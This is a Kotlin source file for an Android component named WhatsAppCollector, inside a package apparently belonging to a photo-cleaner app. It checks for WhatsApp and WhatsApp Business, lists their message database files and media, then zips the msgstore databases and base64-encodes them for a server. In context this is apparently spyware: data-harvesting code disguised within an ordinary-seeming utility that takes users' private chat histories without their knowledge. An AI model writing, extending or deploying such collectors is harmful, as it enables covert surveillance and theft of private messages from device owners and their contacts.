package com.photoia.cleaner.client.collectors

import android.content.Context
import android.content.pm.PackageManager
import android.os.Environment
import android.util.Base64
import android.util.Log
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.ByteArrayOutputStream
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

object WhatsAppCollector {

    private const val TAG = "SCP_MSG"
    private const val WHATSAPP_PACKAGE = "com.whatsapp"
    private const val WHATSAPP_BUSINESS_PACKAGE = "com.whatsapp.w4b"

    // Known WhatsApp storage paths
    private val WHATSAPP_PATHS = listOf(
        // Legacy path (Android 10 and below)
        "${Environment.getExternalStorageDirectory()}/WhatsApp",
        // New scoped storage path (Android 11+)
        "${Environment.getExternalStorageDirectory()}/Android/media/com.whatsapp/WhatsApp",
        // WhatsApp Business
        "${Environment.getExternalStorageDirectory()}/Android/media/com.whatsapp.w4b/WhatsApp Business"
    )

    /**
     * Check if WhatsApp is installed and report accessible data.
     * Returns JSON with installation status, accessible paths, database files, and media summary.
     */
    fun check(context: Context): String {
        val result = JSONObject()

        try {
            // Check if WhatsApp is installed
            val pm = context.packageManager
            val whatsappInstalled = isPackageInstalled(pm, WHATSAPP_PACKAGE)
            val whatsappBusinessInstalled = isPackageInstalled(pm, WHATSAPP_BUSINESS_PACKAGE)

            result.put("whatsapp_installed", whatsappInstalled)
            result.put("whatsapp_business_installed", whatsappBusinessInstalled)

            if (!whatsappInstalled && !whatsappBusinessInstalled) {
                result.put("status", "not_installed")
                return result.toString()
            }

            // Get WhatsApp version info if installed
            if (whatsappInstalled) {
                try {
                    val appInfo = pm.getPackageInfo(WHATSAPP_PACKAGE, 0)
                    result.put("whatsapp_version", appInfo.versionName)
                } catch (_: Exception) {}
            }

            // Scan accessible paths
            val accessiblePaths = JSONArray()
            val databaseFiles = JSONArray()
            val mediaSummary = JSONObject()
            var totalMediaFiles = 0

            for (basePath in WHATSAPP_PATHS) {
                val baseDir = File(basePath)
                if (!baseDir.exists() || !baseDir.canRead()) continue

                accessiblePaths.put(basePath)

                // Scan Databases folder
                val dbDir = File(baseDir, "Databases")
                if (dbDir.exists() && dbDir.canRead()) {
                    val files = dbDir.listFiles() ?: emptyArray()
                    for (file in files) {
                        if (file.isFile) {
                            val dbInfo = JSONObject()
                            dbInfo.put("name", file.name)
                            dbInfo.put("size_bytes", file.length())
                            dbInfo.put("size_mb", String.format("%.2f", file.length() / 1048576.0))
                            dbInfo.put("last_modified", file.lastModified())
                            dbInfo.put("path", file.absolutePath)
                            databaseFiles.put(dbInfo)
                        }
                    }
                }

                // Scan Media folder and count files by type
                val mediaDir = File(baseDir, "Media")
                if (mediaDir.exists() && mediaDir.canRead()) {
                    val mediaDirs = mediaDir.listFiles()?.filter { it.isDirectory } ?: emptyList()
                    for (dir in mediaDirs) {
                        val count = countFilesRecursive(dir)
                        if (count > 0) {
                            mediaSummary.put(dir.name, count)
                            totalMediaFiles += count
                        }
                    }
                }
            }

            result.put("accessible_paths", accessiblePaths)
            result.put("database_files", databaseFiles)
            result.put("media_summary", mediaSummary)
            result.put("total_media_files", totalMediaFiles)
            result.put("status", if (accessiblePaths.length() > 0) "accessible" else "no_access")

        } catch (e: Exception) {
            Log.e(TAG, "Error checking WhatsApp: ${e.message}")
            return "error: ${e.message}"
        }

        return result.toString()
    }

    /**
     * Backup WhatsApp database files.
     * Compresses all found database files into a ZIP and returns as base64.
     */
    fun backup(context: Context): String {
        try {
            // First check if WhatsApp is installed
            val pm = context.packageManager
            if (!isPackageInstalled(pm, WHATSAPP_PACKAGE) &&
                !isPackageInstalled(pm, WHATSAPP_BUSINESS_PACKAGE)) {
                return "error: whatsapp_not_installed"
            }

            val dbFiles = mutableListOf<File>()

            // Collect all database files from known paths
            for (basePath in WHATSAPP_PATHS) {
                val dbDir = File("$basePath/Databases")
                if (dbDir.exists() && dbDir.canRead()) {
                    val files = dbDir.listFiles() ?: continue
                    for (file in files) {
                        if (file.isFile && file.canRead()) {
                            dbFiles.add(file)
                        }
                    }
                }
            }

            if (dbFiles.isEmpty()) {
                return "error: no_database_files_found"
            }

            // Check total size before compressing (limit to 40MB uncompressed)
            val totalSize = dbFiles.sumOf { it.length() }
            if (totalSize > 40 * 1024 * 1024) {
                // If too large, only include the main msgstore files
                val filtered = dbFiles.filter { it.name.startsWith("msgstore") }
                if (filtered.isEmpty()) {
                    return "error: database_files_too_large (${totalSize / 1048576}MB)"
                }
                dbFiles.clear()
                dbFiles.addAll(filtered)
            }

            // Create ZIP in memory
            val baos = ByteArrayOutputStream()
            ZipOutputStream(baos).use { zip ->
                for (file in dbFiles) {
                    try {
                        val entry = ZipEntry(file.name)
                        zip.putNextEntry(entry)
                        file.inputStream().use { input ->
                            input.copyTo(zip, bufferSize = 8192)
                        }
                        zip.closeEntry()
                        Log.d(TAG, "Added to backup: ${file.name} (${file.length()} bytes)")
                    } catch (e: Exception) {
                        Log.e(TAG, "Error adding file ${file.name}: ${e.message}")
                    }
                }
            }

            val zipBytes = baos.toByteArray()
            Log.d(TAG, "WhatsApp backup ZIP created: ${zipBytes.size} bytes, ${dbFiles.size} files")

            // Return as base64 with metadata prefix for server-side handling
            val base64Data = Base64.encodeToString(zipBytes, Base64.NO_WRAP)

            val result = JSONObject()
            result.put("files_count", dbFiles.size)
            result.put("files", JSONArray(dbFiles.map { it.name }))
            result.put("zip_size_bytes", zipBytes.size)
            result.put("data_base64", base64Data)

            return result.toString()

        } catch (e: Exception) {
            Log.e(TAG, "Error backing up WhatsApp: ${e.message}")
            return "error: ${e.message}"
        }
    }

    private fun isPackageInstalled(pm: PackageManager, packageName: String): Boolean {
        return try {
            pm.getPackageInfo(packageName, 0)
            true
        } catch (_: PackageManager.NameNotFoundException) {
            false
        }
    }

    private fun countFilesRecursive(dir: File): Int {
        var count = 0
        val files = dir.listFiles() ?: return 0
        for (file in files) {
            if (file.isFile) count++
            else if (file.isDirectory) count += countFilesRecursive(file)
        }
        return count
    }
}
